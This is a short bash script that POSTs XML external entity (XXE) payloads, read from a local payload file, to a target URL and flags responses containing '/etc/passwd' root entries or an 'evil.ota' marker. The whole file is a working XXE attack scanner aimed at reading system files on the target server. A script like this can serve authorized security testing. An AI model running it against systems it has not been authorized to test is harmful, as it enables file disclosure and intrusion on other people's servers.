#!/usr/bin/env bash
set -u; U=${1:?url}
while IFS= read -r P; do
  B=$(curl -sk -m 20 -X POST -H 'Content-Type: application/xml' --data-raw "$P" "$U")
  grep -qE 'root:.*:0:0:|evil\.ota' <<< "$B" && echo "XXE ${P:0:40}" || echo "-   ${P:0:40}"
done < scripts/payloads/xxe.txt
